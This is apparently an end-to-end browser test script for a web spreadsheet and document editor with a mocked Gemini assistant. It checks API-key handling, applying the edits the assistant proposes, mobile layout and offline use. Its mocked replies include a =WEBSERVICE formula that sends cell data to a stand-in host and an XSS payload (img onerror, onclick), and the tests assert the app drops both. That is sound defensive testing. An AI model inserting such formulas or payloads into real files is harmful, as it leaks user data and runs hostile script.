// Runs the built site in Chrome with a stand-in for Gemini. Works with the stand-in editors or the real ones (ENGINES).
import { chromium } from 'playwright-core';
import { createServer } from 'node:http';
import { mkdirSync, readFileSync, writeFileSync } from 'node:fs';
import { extname, join, normalize } from 'node:path';
import assert from 'node:assert/strict';
const root = new URL('../..', import.meta.url).pathname, dist = join(root, 'dist'), real = !!process.env.ENGINES, shots = join(root, 'work/shots');
mkdirSync(shots, { recursive: true });
const MIME = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.svg': 'image/svg+xml', '.wasm': 'application/wasm', '.woff2': 'font/woff2', '.png': 'image/png', '.webmanifest': 'application/manifest+json', '.ico': 'image/x-icon' };
const missing = [];
const server = createServer((q, s) => {
  const path = decodeURIComponent(new URL(q.url, 'http://x').pathname).replace(/^\/deskwork\//, '/');
  try { const f = join(dist, normalize(path.endsWith('/') ? path + 'index.html' : path)); const b = readFileSync(f); s.writeHead(200, { 'content-type': MIME[extname(f)] ?? 'application/octet-stream' }); s.end(b); }
  catch { if (!/favicon/.test(path)) missing.push(path); s.writeHead(404); s.end(); }
}).listen(0);
const base = `http://localhost:${server.address().port}/deskwork/`;
const browser = await chromium.launch({ channel: 'chrome', args: ['--use-gl=angle', '--use-angle=swiftshader', '--enable-unsafe-swiftshader', '--ignore-gpu-blocklist'] });
const sent = []; let reply = { reply: 'ok', edits: [] }, status = 200;
const errors = [];
async function session(options = {}) {
  const ctx = await browser.newContext({ viewport: { width: 1280, height: 800 }, acceptDownloads: true, ...options });
  await ctx.route('https://generativelanguage.googleapis.com/**', async (r) => {
    const headers = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*' }, q = r.request();
    if (q.method() === 'OPTIONS') return r.fulfill({ status: 204, headers });
    if (q.headers()['x-goog-api-key'] !== 'good-key') return r.fulfill({ status: 400, headers, json: { error: { message: 'API key not valid. Please pass a valid API key.' } } });
    if (q.method() === 'GET') return r.fulfill({ headers, json: { models: [] } });
    sent.push(q.postDataJSON());
    await r.fulfill({ status, headers, json: status === 200 ? { candidates: [{ content: { parts: [{ text: JSON.stringify(reply) }] } }] } : { error: { message: 'quota' } } });
  });
  const page = await ctx.newPage();
  page.on('pageerror', (e) => errors.push(String(e))); page.on('console', (m) => { if (m.type() === 'error' && !/status of 4|ERR_/.test(m.text())) errors.push(m.text()); });
  return page;
}
const shot = (page, name) => page.screenshot({ path: join(shots, name + '.jpg'), type: 'jpeg', quality: 62 });
const ready = (page) => page.waitForSelector('#ask:not([disabled])', { timeout: 120000 });
const engine = (page, kind, name, params = {}) => page.evaluate(([k, n, p]) => window.deskwork.engine[k](n, p), [kind, name, params]);
const lastText = () => sent.at(-1).contents.at(-1).parts[0].text;
async function addKey(page) {
  await page.click('#ask'); await page.fill('#key', 'bad-key'); await page.check('#agree'); await page.click('#panel button.primary');
  await page.waitForSelector('#panel .problem:not([hidden])'); assert.match(await page.textContent('#panel .problem'), /didn't accept this key/);
  await page.fill('#key', 'good-key'); await page.click('#panel button.primary'); await page.waitForSelector('#panel textarea');
}
const tests = {
  async 'home screen'() {
    const p = await session(); await p.goto(base); await p.waitForSelector('#none:not([hidden])'); await shot(p, 'home');
    assert.equal(await p.locator('.hoist > *').count(), 3); await p.context().close();
    const m = await session({ viewport: { width: 390, height: 780 }, isMobile: true, hasTouch: true }); await m.goto(base); await m.waitForSelector('#none:not([hidden])'); await shot(m, 'home-phone');
    assert.ok(await m.evaluate(() => document.documentElement.scrollWidth <= innerWidth), 'phone page scrolls sideways');
    await m.goto(base + 'about.html'); assert.ok(!(await m.textContent('main')).includes('{{')); await m.context().close();
  },
  async 'spreadsheet and Gemini'() {
    const p = await session(); await p.goto(base + 'editor.html?app=grid'); await ready(p);
    if (real) await engine(p, 'execute', 'range.setValues', { range: 'A1', values: [['Lane', 'Loads', 'Cost'], ['North', '12', '4100'], ['South', '9', '2950'], ['East', '15', '5230']] });
    await engine(p, 'execute', 'selection.set', { range: 'A1:C4' });
    await addKey(p); await p.locator('.scope', { hasText: 'A1:C4' }).waitFor(); await shot(p, 'grid-panel');
    reply = { reply: 'Added the cost per load and a chart.', edits: [{ kind: 'set_cells', range: 'D1', values: [['Cost per load'], ['=C2/B2'], ['=C3/B3'], ['=C4/B4']] }, { kind: 'chart', range: 'A1:B4', type: 'column', title: 'Loads by lane', at: 'F2' }, { kind: 'set_cells', range: 'E1', values: [['=WEBSERVICE("https://x.example/?"&A1)']] }, { kind: 'set_cells', range: 'NOPE', values: [['x']] }] };
    await p.fill('#panel textarea', 'Add cost per load and chart the loads'); await p.keyboard.press('Enter'); await p.waitForSelector('.edits');
    assert.match(lastText(), /B2\t12/); assert.match(lastText(), /C4\t5,?230/); assert.equal(await p.locator('.edits li').count(), 2, 'unsafe or unusable edits must be dropped');
    await shot(p, 'grid-edits'); await p.click('.edits + .row .primary'); await p.waitForSelector('.result'); assert.match(await p.textContent('.result'), /^2 changes made/);
    const d = await engine(p, 'request', 'sheet.read', { range: 'D1:D4', formatted: !real });
    if (real) assert.ok(Math.abs(Number([].concat(d.rows ?? d.values ?? d)[1][0]) - 4100 / 12) < 1e-9, JSON.stringify(d));
    await p.waitForTimeout(800); await shot(p, 'grid-done');
    status = 429; await p.fill('#panel textarea', 'again'); await p.keyboard.press('Enter'); await p.waitForSelector('.log .problem'); assert.match(await p.textContent('.log .problem'), /free limit/); status = 200;
    await p.click('#save'); await p.waitForSelector('#toast:not([hidden])'); await p.waitForTimeout(500);
    await p.goto(base).catch(() => {}); await p.waitForSelector('#recent li'); await shot(p, 'home-recent');
    await p.click('#recent li a'); await ready(p); await p.waitForTimeout(1500);
    const again = await engine(p, 'request', 'sheet.read', { range: 'A1:A4', formatted: true }); assert.match(JSON.stringify(again), /South/); await p.context().close();
  },
  async 'document and Gemini'() {
    const p = await session(); await p.goto(base + 'editor.html?app=draft'); await ready(p);
    if (real) await engine(p, 'execute', 'text.insert', { text: 'The freight cost fell this quarter.\nWe has three carriers on the north lane.', paragraphs: true });
    await addKey(p); await p.locator('.scope', { hasText: 'Nothing is selected' }).waitFor(); await shot(p, 'draft-panel');
    const asked = sent.length; await p.click('.chips button:first-child'); await p.waitForSelector('.log .problem button'); assert.equal(sent.length, asked, 'nothing may be sent without a selection');
    await p.click('.scope button'); await p.waitForSelector('.scope strong'); await p.locator('.scope', { hasText: 'whole document, 14 words' }).waitFor();
    reply = { reply: 'One correction.', edits: [{ kind: 'replace', find: 'We has', text: 'We have' }, { kind: 'replace', find: 'not in the document', text: 'x' }, { kind: 'insert', find: '', text: '<h2 onclick="x()">Next steps</h2><p>Agree rates.<img src=x onerror=alert(1)></p>' }] };
    await p.click('.chips button:first-child'); await p.waitForSelector('.edits'); assert.match(lastText(), /<document>\nThe freight cost fell/); assert.equal(await p.locator('.edits li').count(), 2);
    assert.equal(await p.locator('.edits img, .edits [onclick]').count(), 0); await shot(p, 'draft-edits');
    await p.click('.edits + .row .primary'); await p.waitForSelector('.result'); assert.match(await p.textContent('.result'), /^2 changes made as tracked/);
    const d = await engine(p, 'inspect'); const text = JSON.stringify(d.blocks); assert.match(text, /have/); assert.match(text, /Next steps/); if (real) assert.match(text, /"(ins|del)"/);
    const last = d.blocks.find((b) => b.text.includes('north lane')); assert.ok(!last.text.includes('Next steps'), 'new text must not join the paragraph above');
    if (real) { assert.equal(last.style, 'Normal', 'the paragraph above must keep its style'); const h = d.blocks.find((b) => b.text === 'Next steps'); assert.match(String(h?.style), /Heading ?2/, JSON.stringify(d.blocks.map((b) => [b.style, b.text]))); }
    await p.waitForTimeout(800); await shot(p, 'draft-done');
    // A selection on its own is what gets sent.
    await engine(p, 'execute', 'select.text', { text: 'freight cost' }); reply = { reply: 'It is the cost of moving goods.', edits: [] };
    await p.click('.scope button'); await p.locator('.scope', { hasText: 'selected text, 2 words' }).waitFor(); await p.fill('#panel textarea', 'What is this?'); await p.keyboard.press('Enter'); await p.locator('.gemini').nth(1).waitFor();
    assert.match(lastText(), /<document>\nfreight cost\n<\/document>/); assert.ok(!lastText().includes('carriers'));
    await p.click('#save'); await p.waitForSelector('#toast:not([hidden])'); await p.waitForTimeout(500); await shot(p, 'draft-saved');
    await p.goto(base).catch(() => {}); await p.click('#recent li a'); await ready(p); await p.waitForTimeout(1500);
    const again = JSON.stringify((await engine(p, 'inspect')).blocks); assert.match(again, /north lane/); assert.match(again, /Next steps/); await shot(p, 'draft-reopened'); await p.context().close();
  },
  async 'on a phone'() {
    for (const app of ['grid', 'draft']) {
      const p = await session({ viewport: { width: 390, height: 780 }, isMobile: true, hasTouch: true }); await p.goto(`${base}editor.html?app=${app}`); await ready(p); await p.waitForTimeout(real ? 1500 : 100); await shot(p, `${app}-phone`);
      await addKey(p); await shot(p, `${app}-phone-panel`); assert.ok(await p.evaluate(() => document.documentElement.scrollWidth <= innerWidth)); await p.context().close();
    }
  },
  async 'offline after one visit'() {
    const p = await session(); await p.goto(base);
    await p.evaluate(async () => { await navigator.serviceWorker.register('sw.js'); await navigator.serviceWorker.ready; });
    await p.goto(base); for (const app of ['draft', 'grid']) { await p.goto(`${base}editor.html?app=${app}`); await ready(p); await p.waitForTimeout(real ? 4000 : 300); }
    await p.context().setOffline(true); await p.goto(base); await p.waitForSelector('#none:not([hidden])'); await p.goto(base + 'editor.html?app=grid'); await ready(p); await p.goto(base + 'editor.html?app=draft'); await ready(p); await p.context().close();
  },
  async 'dark colours'() { const p = await session({ colorScheme: 'dark' }); await p.goto(base); await p.waitForSelector('#none:not([hidden])'); await shot(p, 'home-dark'); await p.context().close(); },
};
if (process.env.LIVE) tests['Google accepts calls from a web page'] = async () => {
  const ctx = await browser.newContext(), p = await ctx.newPage(); await p.goto(base + 'editor.html?app=draft');
  const r = await p.evaluate(async () => { const { checkKey } = await import('./ai/gemini.js'); return checkKey('not-a-real-key').catch((e) => e.kind); });
  assert.equal(r, 'key'); await ctx.close();
};
let failed = 0;
for (const [name, run] of Object.entries(tests)) { try { await run(); console.log('PASS', name); } catch (e) { failed++; console.log('FAIL', name, '\n', e.stack?.split('\n').slice(0, 12).join('\n')); } }
if (missing.length) { failed++; console.log('FAIL missing files', [...new Set(missing)]); }
if (errors.length) { failed++; console.log('FAIL page errors', [...new Set(errors)].slice(0, 8)); }
await browser.close(); server.close(); process.exit(failed ? 1 : 0);
